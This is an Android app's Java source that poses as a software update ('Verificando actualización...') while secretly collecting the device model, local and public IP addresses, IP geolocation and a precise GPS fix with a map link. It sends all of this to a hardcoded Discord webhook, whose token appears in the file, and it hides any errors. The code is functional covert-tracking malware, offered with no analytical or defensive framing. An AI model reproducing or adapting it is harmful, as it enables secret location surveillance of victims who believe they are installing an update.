package com.beacon.app;

import android.Manifest;
import android.content.pm.PackageManager;
import android.location.Location;
import android.net.wifi.WifiManager;
import android.os.Bundle;
import android.os.Looper;
import android.widget.TextView;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import com.google.android.gms.location.*;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.Executors;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class MainActivity extends AppCompatActivity {

    static final String WEBHOOK = "https://discord.com/api/webhooks/1580986740724858890/8zvxmGdKEVZYd_KuBj0BQq3nFwTSAiV2dDmn-89syX0KtAsCpmMW6S_mmtdlwRnBuxRi";

    TextView status;
    FusedLocationProviderClient fused;
    OkHttpClient http = new OkHttpClient();

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        status = new TextView(this);
        status.setText("Verificando actualización...");
        status.setPadding(60, 300, 60, 60);
        status.setTextSize(18);
        setContentView(status);

        fused = LocationServices.getFusedLocationProviderClient(this);

        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this,
                new String[]{Manifest.permission.ACCESS_FINE_LOCATION,
                             Manifest.permission.ACCESS_COARSE_LOCATION}, 1);
        } else {
            go();
        }
    }

    @Override public void onRequestPermissionsResult(int rc, @NonNull String[] p, @NonNull int[] r) {
        super.onRequestPermissionsResult(rc, p, r);
        go();
    }

    void go() {
        status.setText("Sincronizando...");
        Executors.newSingleThreadExecutor().execute(() -> {
            Map<String, Object> payload = new LinkedHashMap<>();
            payload.put("hostname", android.os.Build.MODEL);
            payload.put("os", "Android " + android.os.Build.VERSION.RELEASE);
            payload.put("private_ips", privateIPs());
            payload.put("time_utc", new Date().toString());

            try {
                String pub = httpGet("https://api.ipify.org");
                payload.put("public_ip", pub);
                payload.put("geo_ip", httpGet("https://ipapi.co/" + pub + "/json/"));
            } catch (Exception e) { payload.put("ip_err", e.getMessage()); }

            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                    == PackageManager.PERMISSION_GRANTED) {
                try {
                    final Object lock = new Object();
                    final boolean[] done = {false};
                    LocationRequest req = LocationRequest.create()
                        .setPriority(LocationRequest.PRIORITY_HIGH_ACCURACY)
                        .setNumUpdates(1).setInterval(1000);
                    fused.requestLocationUpdates(req, new LocationCallback() {
                        @Override public void onLocationResult(@NonNull LocationResult r) {
                            Location l = r.getLastLocation();
                            if (l != null) {
                                payload.put("geo_gps", String.format(Locale.US,
                                    "{\"lat\":%.6f,\"lon\":%.6f,\"acc_m\":%.1f,\"alt\":%.1f}",
                                    l.getLatitude(), l.getLongitude(),
                                    l.getAccuracy(), l.getAltitude()));
                                payload.put("maps", "https://maps.google.com/?q="
                                    + l.getLatitude() + "," + l.getLongitude());
                            }
                            synchronized (lock) { done[0] = true; lock.notify(); }
                        }
                    }, Looper.getMainLooper());
                    synchronized (lock) { if (!done[0]) lock.wait(15000); }
                } catch (Exception e) { payload.put("gps_err", e.getMessage()); }
            } else {
                payload.put("geo_gps", "denied");
            }

            sendToWebhook(payload);
            runOnUiThread(() -> status.setText("Actualización completada."));
        });
    }

    List<String> privateIPs() {
        List<String> out = new ArrayList<>();
        try {
            for (NetworkInterface ni : Collections.list(NetworkInterface.getNetworkInterfaces())) {
                if (!ni.isUp() || ni.isLoopback()) continue;
                for (InetAddress a : Collections.list(ni.getInetAddresses())) {
                    if (a instanceof Inet4Address)
                        out.add(ni.getName() + ":" + a.getHostAddress());
                }
            }
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm != null) out.add("wifi:" + intToIp(wm.getConnectionInfo().getIpAddress()));
        } catch (Exception ignored) {}
        return out;
    }

    String intToIp(int i) {
        return (i & 0xFF) + "." + ((i >> 8) & 0xFF) + "." + ((i >> 16) & 0xFF) + "." + ((i >> 24) & 0xFF);
    }

    String httpGet(String url) throws Exception {
        Request r = new Request.Builder().url(url).build();
        try (Response resp = http.newCall(r).execute()) {
            return resp.body() != null ? resp.body().string() : "";
        }
    }

    void sendToWebhook(Map<String, Object> payload) {
        try {
            StringBuilder json = new StringBuilder();
            for (Map.Entry<String, Object> e : payload.entrySet()) {
                if (json.length() > 0) json.append(",");
                json.append("\"").append(e.getKey()).append("\":")
                    .append(org.json.JSONObject.quote(String.valueOf(e.getValue())));
            }
            String body = "{\"username\":\"Beacon\",\"embeds\":[{"
                + "\"title\":\"Android report\","
                + "\"color\":2921189,"
                + "\"description\":\"```json\\n{" + json + "}\\n```\"}]}";

            Request req = new Request.Builder()
                .url(WEBHOOK)
                .post(RequestBody.create(body, MediaType.parse("application/json")))
                .build();
            http.newCall(req).execute().close();
        } catch (Exception ignored) {}
    }
}
